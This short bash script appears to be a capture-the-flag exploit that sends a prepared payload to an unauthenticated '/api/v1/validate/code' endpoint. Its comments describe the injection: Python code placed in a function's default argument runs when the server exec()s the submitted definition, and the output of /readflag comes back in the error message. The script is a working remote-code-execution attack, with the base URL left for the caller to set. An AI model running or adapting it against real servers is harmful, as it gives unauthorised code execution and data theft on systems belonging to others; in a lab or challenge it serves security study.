#!/usr/bin/env bash
# Route A1: validate/code default-argument trick, unauthenticated.
# The default value is evaluated when the validator exec()s the FunctionDef, so
# exec() inside the default runs /readflag and raises with its stdout as the
# message. The message is returned in the 200 body under function.errors.
# Usage: ./run_exfil_a1.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"
curl -sS -i -X POST -H 'Content-Type: application/json' \
  --data-binary @"$DIR/exfil_a1_validate_defaultarg.json" "$BASE/api/v1/validate/code"
